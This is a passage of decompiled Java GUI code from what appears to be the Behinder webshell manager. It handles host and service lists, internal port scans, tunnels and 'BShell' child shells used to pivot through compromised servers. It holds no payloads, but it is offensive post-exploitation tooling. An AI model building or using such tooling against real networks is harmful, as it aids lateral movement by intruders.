        this.bShellFlowPane.getChildren().add(0, box);
    }

    private void loadBShellList() {
        this.bShellFlowPane.getChildren().clear();
        try {
            List<BShell> bShellList = this.bShellDao.findBShellByShellId(this.shellID);
            for (BShell bShell : bShellList) {
                this.addBShellBox(bShell);
            }
        } catch (Exception exception) {
            exception.printStackTrace();
        }
        if (this.waitReverse) {
            this.addBShellReverseTemplate(this.listenPort);
        }
    }

    private void initHostDetail() throws Exception {
        VBox box = new VBox();
        Tooltip tooltip = new Tooltip("\u53cc\u51fb\u8be5\u533a\u57df\u53ef\u5feb\u901f\u8fd4\u56de\u5217\u8868");
        Tooltip.install(box, tooltip);
        ImageView hostItem = new ImageView();
        Image hostIcon = new Image(new ByteArrayInputStream(Utils.getResourceData("net/rebeyond/behinder/resource/host.png")));
        hostItem.setImage(hostIcon);
        hostItem.setFitHeight(30.0);
        hostItem.setPreserveRatio(true);
        Label hostIP = new Label();
        hostIP.setStyle("-fx-text-fill:#00ff00");
        Label hostComment = new Label();
        hostComment.setStyle("-fx-text-fill:#00ff00");
        Label hostOS = new Label("OS\uff1aLinux");
        hostOS.setStyle("-fx-text-fill:#00ff00");
        box.getChildren().addAll((Node[])new Node[]{hostItem, hostIP, hostComment, hostOS});
        box.setStyle("-fx-border-width: 1; -fx-border-insets: 5; -fx-border-style: dashed; -fx-border-color: green;");
        box.setPadding(new Insets(5.0));
        box.setAlignment(Pos.CENTER);
        box.setOnMouseClicked(event -> {
            if (event.getClickCount() == 2) {
                event.consume();
                try {
                    this.switchAssetPane("list");
                } catch (Exception e) {
                    e.printStackTrace();
                }
            }
        });
        GridPane.setMargin(box, new Insets(10.0, 0.0, 0.0, 0.0));
        VBox portViewBox = new VBox();
        ScrollPane portViewScrollContainer = new ScrollPane();
        portViewScrollContainer.setContent(portViewBox);
        portViewScrollContainer.setFitToWidth(true);
        portViewScrollContainer.setFitToHeight(true);
        portViewScrollContainer.setStyle("-fx-border-width: 1; -fx-border-insets: 5; -fx-border-style: dashed; -fx-border-color: green;-fx-background-color:black;");
        portViewScrollContainer.setOpacity(100.0);
        portViewBox.setStyle("-fx-background-color:black;");
        portViewBox.setPadding(new Insets(5.0));
        portViewBox.setAlignment(Pos.CENTER);
        GridPane.setMargin(portViewBox, new Insets(10.0, 0.0, 0.0, 0.0));
        VBox nameViewBox = new VBox();
        nameViewBox.setStyle("-fx-border-width: 1; -fx-border-insets: 5; -fx-border-style: dashed; -fx-border-color: green;");
        nameViewBox.setPadding(new Insets(5.0));
        nameViewBox.setAlignment(Pos.CENTER);
        GridPane.setMargin(nameViewBox, new Insets(10.0, 0.0, 0.0, 0.0));
        this.hostDetailGridPane.setOpacity(0.0);
        this.hostDetailGridPane.add(box, 0, 0);
        this.hostDetailGridPane.add(portViewScrollContainer, 0, 1);
    }

    private void fillHostDetail(Host host) {
        VBox hostDetailBox = (VBox)this.hostDetailGridPane.getChildren().get(2);
        Label hostIP = (Label)hostDetailBox.getChildren().get(1);
        hostIP.setText("IP\u5730\u5740\uff1a" + host.getIp());
        Label hostComment = (Label)hostDetailBox.getChildren().get(2);
        hostComment.setText("\u5907\u6ce8\uff1a" + host.getComment());
        Label hostOS = (Label)hostDetailBox.getChildren().get(3);
        hostOS.setText(host.getOs());
    }

    private void initPluginMenu(Menu menu) {
        JSONArray pluginList = this.loadPluginList();
        for (int i = 0; i < pluginList.length(); ++i) {
            JSONObject pluginGroupObj = pluginList.getJSONObject(i);
            JSONArray pluginGroupArr = pluginGroupObj.getJSONArray("children");
            Menu groupMenu = new Menu(pluginGroupObj.getString("name"));
            menu.getItems().add(groupMenu);
            for (int j = 0; j < pluginGroupArr.length(); ++j) {
                Plugin plugin = (Plugin)pluginGroupArr.get(j);
                MenuItem menuItem = new MenuItem(plugin.getName());
                menuItem.setOnAction(event -> {
                    TabPane tabPane = (TabPane)((GridPane)this.statusLabel.getParent().getParent()).getChildren().get(2);
                    tabPane.getSelectionModel().selectNext();
                    String IPAddress = (String)menu.getParentPopup().getUserData();
                    Host host = new Host();
                    host.setIp(IPAddress);
                    this.pluginViewController.loadPluginFromHost(plugin, host);
                });
                groupMenu.getItems().add(menuItem);
            }
        }
    }

    private boolean hostBoxExists(String ip) {
        for (Node box : this.hostFlowPane.getChildren()) {
            Label ipLabel = (Label)((VBox)box).getChildren().get(1);
            if (!ipLabel.getText().trim().equals(ip.trim())) continue;
            return true;
        }
        return false;
    }

    private boolean serviceBoxExists(Service service) {
        for (Node box : this.hostFlowPane.getChildren()) {
            if (box.getUserData() != service) continue;
            return true;
        }
        return false;
    }

    private Node getHostBoxByIp(String ip) {
        for (Node box : this.hostFlowPane.getChildren()) {
            Label ipLabel = (Label)((VBox)box).getChildren().get(1);
            if (!ipLabel.getText().trim().equals(ip.trim())) continue;
            return box;
        }
        return null;
    }

    private void addService(String ip, String port, String name, String version2, String banner) throws Exception {
        Service service = new Service();
        service.setName(name);
        service.setPort(Integer.parseInt(port));
        service.setVersion(version2);
        service.setBanner(banner);
        service.setAddTime(Utils.getCurrentDate());
        service.setComment(ip);
        Host host = this.hostDao.findHostByShellIdAndIp(this.shellID, ip);
        if (host == null) {
            host = new Host();
            host.setIp(ip);
            host.setShellId(this.shellID);
            this.hostDao.addEntity(host);
            host = this.hostDao.findHostByShellIdAndIp(this.shellID, ip);
        }
        int hostId = host.getId();
        service.setHostId(hostId);
        try {
            this.addServiceDB(service);
        } catch (Exception exception) {
            // empty catch block
        }
        this.addServiceDetailBox(service, this.serviceFlowPane, false);
    }

    private void addServiceDB(Service service) throws Exception {
        this.hostDao.addEntity(service);
    }

    private void addServiceDetailBox(Service service, FlowPane flowPane, boolean isShowIp) {
        VBox box = new VBox();
        Label portLabel = new Label("\u3010\u7aef\u53e3\u3011\uff1a" + service.getPort());
        portLabel.setStyle("-fx-text-fill:#00ff00");
        Label ipLabel = new Label("\u3010IP\u3011\uff1a" + service.getComment());
        ipLabel.setStyle("-fx-text-fill:#00ff00");
        Label serviceLabel = new Label("\u3010\u670d\u52a1\u3011\uff1a" + service.getName());
        serviceLabel.setStyle("-fx-text-fill:#00ff00");
        Label versionLabel = new Label("\u3010\u7248\u672c\u3011\uff1a" + service.getVersion());
        versionLabel.setStyle("-fx-text-fill:#00ff00");
        Label bannerLabel = new Label("\u3010Banner\u3011\uff1a" + service.getBanner());
        bannerLabel.setWrapText(false);
        bannerLabel.setStyle("-fx-text-fill:#00ff00");
        bannerLabel.setTextOverrun(OverrunStyle.CENTER_ELLIPSIS);
        if (isShowIp) {
            box.getChildren().addAll((Node[])new Node[]{portLabel, ipLabel, serviceLabel, versionLabel, bannerLabel});
        } else {
            box.getChildren().addAll((Node[])new Node[]{portLabel, serviceLabel, versionLabel, bannerLabel});
        }
        box.setStyle("-fx-border-width: 1; -fx-border-insets: 5; -fx-border-style: dashed; -fx-border-color: green;");
        box.setPadding(new Insets(5.0));
        box.setPrefWidth(600.0);
        box.setSpacing(10.0);
        box.setUserData(service.getId());
        VBox.setMargin(box, new Insets(10.0, 0.0, 0.0, 0.0));
        flowPane.getChildren().add(box);
        box.setOnContextMenuRequested(event -> {
            this.serviceContextMenu.setUserData(service);
            this.serviceContextMenu.show(box.getScene().getWindow(), event.getScreenX() + 5.0, event.getScreenY() + 5.0);
        });
        box.hoverProperty().addListener((observable2, oldValue, newValue) -> {
            if (newValue.booleanValue()) {
                this.setBoxBackground(box);
            } else {
                this.removeBoxBackground(box);
            }
        });
    }

    private VBox addServiceBox(Service service) throws Exception {
        if (this.serviceBoxExists(service)) {
            return null;
        }
        VBox box = new VBox();
        ImageView hostItem = new ImageView();
        Image hostIcon = new Image(new ByteArrayInputStream(Utils.getResourceData("net/rebeyond/behinder/resource/host.png")));
        hostItem.setImage(hostIcon);
        hostItem.setFitHeight(30.0);
        hostItem.setPreserveRatio(true);
        Label serviceInfo = new Label(service.getPort() + "/" + service.getName());
        serviceInfo.setStyle("-fx-text-fill:#00ff00");
        box.getChildren().add(hostItem);
        box.getChildren().add(serviceInfo);
        box.setPadding(new Insets(10.0));
        box.setAlignment(Pos.CENTER);
        box.setOnContextMenuRequested(event -> {
            this.serviceContextMenu.setUserData(service);
            this.serviceContextMenu.show(box.getScene().getWindow(), event.getScreenX() + 5.0, event.getScreenY() + 5.0);
            event.consume();
        });
        box.setOnMouseEntered(event -> {
            VBox v = (VBox)event.getSource();
            v.setStyle("-fx-background-color:green");
        });
        box.setOnMouseExited(event -> {
            VBox v = (VBox)event.getSource();
            v.setStyle("-fx-background-color:black");
        });
        box.setOnMouseClicked(event -> {
            if (event.getClickCount() == 2) {
                event.consume();
            }
        });
        this.serviceFlowPane.getChildren().add(box);
        return box;
    }

    private void setBoxBackground(VBox box) {
        box.setStyle("-fx-background-color:green;-fx-border-width: 1; -fx-border-insets: 5; -fx-border-style: dashed; -fx-border-color: pink;");
    }

    private void removeBoxBackground(VBox box) {
        box.setStyle("-fx-background-color:black;-fx-border-width: 1; -fx-border-insets: 5; -fx-border-style: dashed; -fx-border-color: green;");
    }

    private void setLabelBackground(Label label) {
        label.setStyle("-fx-background-color:green;-fx-text-fill:#00ff00;");
    }

    private void removeLabelBackground(Label label) {
        label.setStyle("-fx-background-color:black;-fx-text-fill:#00ff00;");
    }

    private void addHost(String ip) throws Exception {
        Host host = new Host();
        host.setIp(ip);
        host.setShellId(this.shellID);
        host.setAddTime(Utils.getCurrentDate());
        try {
            this.addHostDB(host);
        } catch (AlreadyExistException alreadyExistException) {
            // empty catch block
        }
        this.addHostBox(ip);
    }

    private void addHostDB(Host host) throws Exception {
        host.setShellId(this.shellID);
        this.hostDao.addEntity(host);
    }

    private VBox addHostBox(String IPAddress) throws Exception {
        if (this.hostBoxExists(IPAddress)) {
            return null;
        }
        Host host = new Host();
        host.setIp(IPAddress);
        host.setAddTime(Utils.getCurrentDate());
        VBox box = new VBox();
        ImageView hostItem = new ImageView();
        Image hostIcon = new Image(new ByteArrayInputStream(Utils.getResourceData("net/rebeyond/behinder/resource/host.png")));
        hostItem.setImage(hostIcon);
        hostItem.setFitHeight(30.0);
        hostItem.setPreserveRatio(true);
        Label hostIP = new Label(IPAddress);
        hostIP.setStyle("-fx-text-fill:#00ff00");
        box.getChildren().add(hostItem);
        box.getChildren().add(hostIP);
        box.setPadding(new Insets(10.0));
        box.setAlignment(Pos.CENTER);
        box.setOnContextMenuRequested(event -> {
            this.hostContextMenu.setUserData(IPAddress);
            this.hostContextMenu.show(box.getScene().getWindow(), event.getScreenX() + 5.0, event.getScreenY() + 5.0);
            event.consume();
        });
        box.setOnMouseEntered(event -> {
            VBox v = (VBox)event.getSource();
            v.setStyle("-fx-background-color:green");
        });
        box.setOnMouseExited(event -> {
            VBox v = (VBox)event.getSource();
            v.setStyle("-fx-background-color:black");
        });
        box.setOnMouseClicked(event -> {
            if (event.getClickCount() == 2) {
                event.consume();
                try {
                    this.expandHost(IPAddress);
                    this.switchAssetPane("detail");
                } catch (Exception e) {
                    e.printStackTrace();
                    this.statusLabel.setText("\u4e3b\u673a\u8be6\u60c5\u521d\u59cb\u5316\u5931\u8d25\u3002");
                }
            }
        });
        this.hostFlowPane.getChildren().add(box);
        return box;
    }

    private void delHost(String ip) throws Exception {
        Host host = new Host();
        host.setIp(ip);
        this.delHostDB(host);
        this.delHostBox(host);
    }

    private void delHostDB(Host host) throws Exception {
        this.hostDao.deleteHostByIp(host.getIp());
    }

    private void delHostBox(Host host) throws Exception {
        Node node = this.getHostBoxByIp(host.getIp());
        this.hostFlowPane.getChildren().remove(node);
    }

    private String[] getLocalIpArr() {
        String[] localIpArr;
        ArrayList<String> ipList = new ArrayList<String>();
        for (String ip : localIpArr = this.basicInfoMap.get("localIp").split(" ")) {
            if (!Utils.checkIP(ip)) continue;
            ipList.add(ip);
        }
        return ipList.toArray(new String[0]);
    }

    private void decodeEntity(JSONObject object) {
        for (String key : object.keySet()) {
            String value = object.optString(key, "");
            value = new String(Base64.getDecoder().decode(value));
            object.put(key, value);
        }
    }

    private void loadTunnelFlowView(boolean initDead) {
        try {
            List<Tunnel> tunnelList = this.tunnelDao.findTunnelByShellId(this.shellID);
            for (Tunnel tunnel : tunnelList) {
                if (initDead) {
                    tunnel.setStatus(Constants.TUNNEL_STATUS_DEAD);
                    this.tunnelDao.updateStatus(this.shellID, tunnel);
                }
                this.addTunnelBox(tunnel);
            }
        } catch (Exception exception) {
            exception.printStackTrace();
        }
    }

    private void initTunnelFlowView() {
        this.loadTunnelFlowView(true);
    }

    private void refreshTunnelFlowView() {
        this.loadTunnelFlowView(false);
    }

    private void initBShellView() {
        this.loadBShellList();
        this.initBShellBoxContextMenu();
        this.initBShellConsole();
    }

    private void initBShellConsole() {
        String welcome = " __      __       .__                                  __           __________  _________.__           .__  .__   \n/  \\    /  \\ ____ |  |   ____  ____   _____   ____   _/  |_  ____   \\______   \\/   _____/|  |__   ____ |  | |  |  \n\\   \\/\\/   // __ \\|  | _/ ___\\/  _ \\ /     \\_/ __ \\  \\   __\\/  _ \\   |    |  _/\\_____  \\ |  |  \\_/ __ \\|  | |  |  \n \\        /\\  ___/|  |_\\  \\__(  <_> )  Y Y  \\  ___/   |  | (  <_> )  |    |   \\/        \\|   Y  \\  ___/|  |_|  |__\n  \\__/\\  /  \\___  >____/\\___  >____/|__|_|  /\\___  >  |__|  \\____/   |______  /_______  /|___|  /\\___  >____/____/\n       \\/       \\/          \\/            \\/     \\/                         \\/        \\/      \\/     \\/           ";
        String psString = "BShell >";
        this.bShellConsoleTextArea.setText(welcome + "\n\n" + psString);
        this.initConsoleTextArea();
    }

    private void openBShellConsole(BShell bShell) throws Exception {
        JSONObject responseObj;
        this.currentConsoleShellService = this.getChildShellService(bShell);
        boolean result = this.currentConsoleShellService.doConnect();
        if (result && (responseObj = this.currentConsoleShellService.getBasicInfo(Utils.getRandomString(new Random().nextInt(20)))).get("status").equals("success")) {
            this.statusLabel.setText("BShell\u8fde\u63a5\u6210\u529f\u3002");
        }
    }

    private String getCurrentCmd() {
        int lineCount = this.bShellConsoleTextArea.getParagraphs().size();
        String lastLine = ((CharSequence)this.bShellConsoleTextArea.getParagraphs().get(lineCount - 1)).toString();
        if (lastLine.trim().length() == 0) {
            lastLine = ((CharSequence)this.bShellConsoleTextArea.getParagraphs().get(lineCount - 2)).toString();
        }
        int cmdStart = lastLine.indexOf(">") + 1;
        String cmd = lastLine.substring(cmdStart).trim();
        return cmd;
    }

    private void removeCurrentCmd() {
        int lineCount = this.bShellConsoleTextArea.getParagraphs().size();
        String lastLine = ((CharSequence)this.bShellConsoleTextArea.getParagraphs().get(lineCount - 1)).toString();
        if (lastLine.trim().length() == 0) {
            lastLine = ((CharSequence)this.bShellConsoleTextArea.getParagraphs().get(lineCount - 2)).toString();
        }
        int cmdStart = lastLine.indexOf(">") + 1;
        String cmd = lastLine.substring(cmdStart).trim();
        int totalLength = this.bShellConsoleTextArea.getText().length();
        this.bShellConsoleTextArea.deleteText(totalLength - cmd.length(), totalLength);
    }

    private void initConsoleTextArea() {
        this.bShellConsoleTextArea.setOnKeyPressed(keyEvent -> {
            KeyCode keyCode = keyEvent.getCode();
            if (keyCode == KeyCode.BACK_SPACE && this.getCurrentCmd().equals("")) {
                keyEvent.consume();
            }
            if (keyCode == KeyCode.ENTER) {
                String command = this.getCurrentCmd();
                keyEvent.consume();
                this.statusLabel.setText("[!]\u6b63\u5728\u6267\u884c\u64cd\u4f5c\uff0c\u8bf7\u7a0d\u540e\u2026\u2026");
                this.bShellConsoleTextArea.appendText("\n\u8bf7\u7a0d\u540e\u2026\u2026\n");
                String shellResult = null;
                try {
                    this.consoleService.addHistory(command);
                    shellResult = this.consoleService.parseCommand(command);
                } catch (Exception e) {
                    e.printStackTrace();
                    shellResult = "\u547d\u4ee4\u4e0d\u6b63\u786e\nBShell >";
                }
                this.statusLabel.setText("\u64cd\u4f5c\u5df2\u5b8c\u6210\u3002");
                this.bShellConsoleTextArea.appendText(shellResult);
            } else {
                if (keyCode == KeyCode.KP_UP || keyCode == KeyCode.UP) {
                    this.removeCurrentCmd();
                    String historyCmd = this.consoleService.loadHistoryCmd(Constants.HISTORY_DIRECTION_UP);
                    this.bShellConsoleTextArea.appendText(historyCmd);
                    keyEvent.consume();
                    return;
                }
                if (keyCode == KeyCode.KP_DOWN || keyCode == KeyCode.DOWN) {
                    this.removeCurrentCmd();
                    String historyCmd = this.consoleService.loadHistoryCmd(Constants.HISTORY_DIRECTION_DOWN);
                    this.bShellConsoleTextArea.appendText(historyCmd);
                    keyEvent.consume();
                    return;
                }
            }
        });
    }

    private List getChildList(JSONObject childShellEntity, BShell bShell) {
        HashMap<String, Object> childObj = new HashMap<String, Object>();
        childObj.put("childShellEntity", childShellEntity);
        childObj.put("bShell", bShell);
        ArrayList<Map<String, Object>> childList = new ArrayList<Map<String, Object>>();
        if (this.currentShellService.getChildList() != null) {
            childList.addAll(this.currentShellService.getChildList());
        }
        childList.add(childObj);
        return childList;
    }

    private JSONObject getChildShellEntity(BShell bShell) throws Exception {
        JSONObject shellObj = new JSONObject(bShell.getBody().trim());
        String url = shellObj.getString("target");
        String scriptType = shellObj.getString("type");
        JSONObject childShellEntity = new JSONObject(this.shellEntity);
        childShellEntity.put("url", url);
        childShellEntity.put("type", scriptType);
        childShellEntity.put("password", this.shellEntity.get("password"));
        childShellEntity.put("bShell", bShell);
        return childShellEntity;
    }

    private ShellService getChildShellService(BShell bShell) throws Exception {
        JSONObject childShellEntity = this.getChildShellEntity(bShell);
        HashMap<String, Object> childObj = new HashMap<String, Object>();
        childObj.put("childShellEntity", childShellEntity);
        childObj.put("bShell", bShell);
        List childList = this.getChildList(childShellEntity, bShell);
        ShellService childShellService = new ShellService(this.shellEntity, childList);
        return childShellService;
    }

    private void openBShellGui(BShell bShell) throws Exception {
        JSONObject childShellEntity = this.getChildShellEntity(bShell);
        List childList = this.getChildList(childShellEntity, bShell);
        this.childMainWindowController.init(this.shellEntity, bShell, this.shellManager, null, childList);
    }

    private void showAddBShellPane(String IPAddress) {
        Alert inputDialog = Utils.getAlert(Alert.AlertType.NONE);
        inputDialog.setTitle("\u6dfb\u52a0BShell");
        inputDialog.setWidth(800.0);
        inputDialog.setResizable(true);
        Window window = inputDialog.getDialogPane().getScene().getWindow();
        window.setOnCloseRequest(e -> window.hide());
        GridPane proxyGridPane = new GridPane();
        proxyGridPane.setPrefWidth(600.0);
        proxyGridPane.setVgap(15.0);
        ColumnConstraints firstColConfig = new ColumnConstraints();
        firstColConfig.setPercentWidth(20.0);
        firstColConfig.setFillWidth(true);
        ColumnConstraints secondColConfig = new ColumnConstraints();
        secondColConfig.setPercentWidth(80.0);
        secondColConfig.setFillWidth(true);
        proxyGridPane.getColumnConstraints().addAll((ColumnConstraints[])new ColumnConstraints[]{firstColConfig, secondColConfig});
        proxyGridPane.setPadding(new Insets(20.0, 20.0, 0.0, 10.0));
        Label typeLabel = new Label("\u7c7b\u578b\uff1a");
        ComboBox<String> typeCombo = new ComboBox<String>();
        typeCombo.setItems(FXCollections.observableArrayList("TCP", "HTTP"));
        typeCombo.getSelectionModel().select(0);
        ComboBox<String> scriptTypeCombo = new ComboBox<String>();
        scriptTypeCombo.setItems(FXCollections.observableArrayList("jsp", "php", "aspx", "asp"));
        scriptTypeCombo.getSelectionModel().select(0);
        Label nameLabel = new Label("\u540d\u79f0\uff1a");
        TextField nameText = new TextField();
        nameText.setText(IPAddress.replace(".", "_"));
        Label targetLabel = new Label("\u76ee\u6807\u5730\u5740\uff1a");
        TextField targetText = new TextField();
        targetText.setText(IPAddress);
        targetText.textProperty().addListener((observable2, oldValue, newValue) -> {
            if (typeCombo.getSelectionModel().getSelectedIndex() == Constants.BSHELL_TYPE_HTTP) {
                URL url;
                try {
                    url = new URL(targetText.getText().trim());
                } catch (Exception e) {
                    return;
                }
                String extension = url.getPath().substring(url.getPath().lastIndexOf(".") + 1).toLowerCase();
                for (int i = 0; i < scriptTypeCombo.getItems().size(); ++i) {
                    if (!extension.toLowerCase().equals(scriptTypeCombo.getItems().get(i))) continue;
                    scriptTypeCombo.getSelectionModel().select(i);
                }
            }
        });
        Label portLabel = new Label("\u7aef\u53e3\uff1a");
        TextField portText = new TextField();
        Label targetKeyLabel = new Label("\u5bc6\u7801\uff1a");
        TextField targetKeyText = new TextField();
        targetKeyText.setText(this.shellEntity.getString("password") + "(\u4e0e\u4e3bShell\u5bc6\u7801\u4e00\u81f4)");
        targetKeyText.setDisable(true);
        typeCombo.setOnAction(e -> {
            if (typeCombo.getSelectionModel().getSelectedIndex() == 0) {
                targetText.setText(IPAddress);
                targetText.setPromptText("\u8bf7\u8f93\u5165\u76ee\u6807IP\u5730\u5740\u2026\u2026");
                portLabel.setText("\u7aef\u53e3\uff1a");
                proxyGridPane.getChildren().remove(scriptTypeCombo);
                proxyGridPane.add(portText, 1, 3);
            } else {
                targetText.setText("");
                targetText.setPromptText("\u8bf7\u8f93\u5165BShell Url\u2026\u2026");
                portLabel.setText("\u811a\u672c\u7c7b\u578b\uff1a");
                proxyGridPane.getChildren().remove(portText);
                proxyGridPane.add(scriptTypeCombo, 1, 3);
            }
        });
        Button cancelBtn = new Button("\u53d6\u6d88");
        Button saveBtn = new Button("\u4fdd\u5b58");
        saveBtn.setDefaultButton(true);
        saveBtn.setOnAction(e -> {
            String target;
            int bShellType = typeCombo.getSelectionModel().getSelectedIndex();
            String targetIp = target = targetText.getText();
            if (bShellType == Constants.BSHELL_TYPE_HTTP) {
                try {
                    targetIp = new URL(target).getHost();
                } catch (MalformedURLException malformedURLException) {
                    Utils.showErrorMessage("\u9519\u8bef", "URL\u683c\u5f0f\u4e0d\u6b63\u786e");
                    return;
                }
            }
            if (!Utils.checkIP(targetIp)) {
                Utils.showErrorMessage("\u9519\u8bef", "IP\u683c\u5f0f\u4e0d\u6b63\u786e");
                return;
            }
            BShell bShell = new BShell();
            bShell.setType(bShellType);
            bShell.setName(nameText.getText().trim());
            Host childHost = null;
            try {
                childHost = this.hostDao.findHostByShellIdAndIp(this.shellID, targetIp);
                if (childHost == null) {
                    childHost = new Host();
                    childHost.setIp(targetIp);
                    childHost.setShellId(this.shellID);
                    childHost.setAddTime(Utils.getCurrentDate());
                    childHost.setComment("\u6765\u6e90\uff1a\u624b\u52a8\u6dfb\u52a0BShell");
                    this.hostDao.addEntity(childHost);
                    this.addHostBox(targetIp);
                    childHost = this.hostDao.findHostByShellIdAndIp(this.shellID, targetIp);
                }
            } catch (Exception exception) {
                Utils.showErrorMessage("\u9519\u8bef", "BShell\u6dfb\u52a0\u5931\u8d25\u3002");
                return;
            }
            bShell.setHostId(childHost.getId());
            JSONObject bShellBody = new JSONObject();
            if (bShellType == Constants.BSHELL_TYPE_TCP) {
                bShellBody.put("target", target + ":" + portText.getText());
                bShellBody.put("type", "native");
            } else if (bShellType == Constants.BSHELL_TYPE_HTTP) {
                bShellBody.put("target", target);
                bShellBody.put("type", scriptTypeCombo.getValue());
            }
            bShell.setBody(bShellBody.toString());
            bShell.setStatus(Constants.BSHELL_STATUS_DEAD);
            try {
                this.bShellDao.addEntity(bShell);
                this.addBShellBox(bShell);
                this.statusLabel.setText("BShell \u6dfb\u52a0\u6210\u529f\u3002");
            } catch (AlreadyExistException alreadyException) {
                this.statusLabel.setText("\u8be5BShell\u5df2\u5b58\u5728\u3002");
            } catch (Exception exception) {
                this.statusLabel.setText("BShell \u6dfb\u52a0\u5931\u8d25\uff1a" + exception.getMessage());
                exception.printStackTrace();
            }
            inputDialog.getDialogPane().getScene().getWindow().hide();
        });
        cancelBtn.setOnAction(e -> inputDialog.getDialogPane().getScene().getWindow().hide());
        proxyGridPane.add(typeLabel, 0, 1);
        proxyGridPane.add(typeCombo, 1, 1);
        proxyGridPane.add(targetLabel, 0, 2);
        proxyGridPane.add(targetText, 1, 2);
        proxyGridPane.add(portLabel, 0, 3);
        proxyGridPane.add(portText, 1, 3);
        proxyGridPane.add(targetKeyLabel, 0, 4);
        proxyGridPane.add(targetKeyText, 1, 4);
        HBox buttonBox = new HBox();
        buttonBox.setSpacing(20.0);
        buttonBox.setAlignment(Pos.CENTER);
        buttonBox.getChildren().add(cancelBtn);
        buttonBox.getChildren().add(saveBtn);
        GridPane.setColumnSpan(buttonBox, 2);
        proxyGridPane.add(buttonBox, 0, 5);
        inputDialog.getDialogPane().setContent(proxyGridPane);
        inputDialog.showAndWait();
    }

    private void showCustomServiceScan() {
        Alert inputDialog = Utils.getAlert(Alert.AlertType.NONE);
        inputDialog.setTitle("\u81ea\u5b9a\u4e49\u626b\u63cf");
        inputDialog.setWidth(800.0);
        inputDialog.setResizable(true);
        Window window = inputDialog.getDialogPane().getScene().getWindow();
        window.setOnCloseRequest(e -> window.hide());
        GridPane customServiceGridPane = new GridPane();
        customServiceGridPane.setPrefWidth(600.0);
        customServiceGridPane.setVgap(15.0);
        ColumnConstraints firstColConfig = new ColumnConstraints();
        firstColConfig.setPercentWidth(20.0);
        firstColConfig.setFillWidth(true);
        ColumnConstraints secondColConfig = new ColumnConstraints();
        secondColConfig.setPercentWidth(80.0);
        secondColConfig.setFillWidth(true);
        customServiceGridPane.getColumnConstraints().addAll((ColumnConstraints[])new ColumnConstraints[]{firstColConfig, secondColConfig});
        customServiceGridPane.setPadding(new Insets(20.0, 20.0, 0.0, 10.0));
        Label targetIp = new Label("\u76ee\u6807IP\u5217\u8868");
        targetIp.setAlignment(Pos.CENTER_RIGHT);
        TextArea targetIpTxt = new TextArea();
        targetIpTxt.setPrefHeight(50.0);
        Label targetPort = new Label("\u76ee\u6807\u7aef\u53e3\u5217\u8868");
        targetPort.setAlignment(Pos.CENTER_RIGHT);
        TextArea targetPortTxt = new TextArea();
        targetPortTxt.setPrefHeight(50.0);
        Label threadNumLabel = new Label("\u7ebf\u7a0b\u6570\u91cf");
        TextField threadNumTxt = new TextField();
        threadNumTxt.setTextFormatter(new TextFormatter<Number>(new NumberStringConverter()));
        Button confirmBtn = new Button("\u786e\u8ba4");
        Button cancelBtn = new Button("\u53d6\u6d88");
        confirmBtn.setOnAction(event -> {
            String ipList = targetIpTxt.getText();
            String portList = targetPortTxt.getText();
            String threadNum = threadNumTxt.getText();
            this.scanService(ipList, portList, threadNum);
            inputDialog.getDialogPane().getScene().getWindow().hide();
        });
        cancelBtn.setOnAction(e -> inputDialog.getDialogPane().getScene().getWindow().hide());
        customServiceGridPane.add(targetIp, 0, 0);
        customServiceGridPane.add(targetIpTxt, 1, 0);
        customServiceGridPane.add(targetPort, 0, 1);
        customServiceGridPane.add(targetPortTxt, 1, 1);
        customServiceGridPane.add(threadNumLabel, 0, 2);
        customServiceGridPane.add(threadNumTxt, 1, 2);
        HBox buttonBox = new HBox();
        buttonBox.setSpacing(20.0);
        buttonBox.setAlignment(Pos.CENTER);
        buttonBox.getChildren().add(cancelBtn);
        buttonBox.getChildren().add(confirmBtn);
        GridPane.setColumnSpan(buttonBox, 2);
        customServiceGridPane.add(buttonBox, 0, 3);
        inputDialog.getDialogPane().setContent(customServiceGridPane);
        inputDialog.showAndWait();
    }

    private String getLocalIpRange(boolean multiline) {
        String range = "";
        for (String ip : this.getLocalIpArr()) {
            String start = ip.substring(0, ip.lastIndexOf(".")) + ".1";
            String stop = ip.substring(0, ip.lastIndexOf(".")) + ".254";
            range = range + start + "-" + stop + ",";
            if (!multiline) continue;
            range = range + "\n";
        }
        range = range.endsWith(",") ? range.substring(0, range.length() - 1) : range;
        return range;
    }

    private void filter(String type, String keyword) throws Exception {
        if (type.equals("host")) {
            List<Host> hostList = this.hostDao.searchHostByShellIdAndIpOrComment(this.shellID, keyword);
            this.loadHosts(hostList);
        } else if (type.equals("service")) {
            List<Service> serviceList = this.serviceDao.searchServiceByShellIdAndNameOrPort(this.shellID, keyword);
            this.loadServices(serviceList);
        }
    }
}

